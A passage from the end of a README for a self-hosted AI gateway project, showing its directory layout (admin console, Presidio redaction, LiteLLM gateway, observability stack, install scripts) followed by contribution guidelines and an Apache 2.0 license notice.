├── admin/web/                     console UI (React + TypeScript + Tailwind)
├── presidio/                      Presidio image + French spaCy model
├── litellm/                       optional gateway to non-Anthropic providers
├── observability/                 OTel Collector, Prometheus, Loki, Grafana dashboards
├── deploy/nginx/                  optional reverse proxy for the console
├── tests/                         pytest suite
├── scripts/smoke-test.sh          end-to-end verification
├── docker-compose.yml
├── install.sh / uninstall.sh
└── .env.example
```

## Contributing

Issues and pull requests are welcome. Please run the test suite before submitting, and never include real
client data, credentials or personal information in issues, commits or test fixtures.

By submitting a contribution, you agree that it is licensed under the Apache License 2.0.

## License

Copyright © 2026 Alexweb97.

Licensed under the [Apache License, Version 2.0](LICENSE). You may use, modify and distribute this software,
including for commercial purposes, provided you retain the copyright notice and the license. The software is
provided "as is", without warranty of any kind.
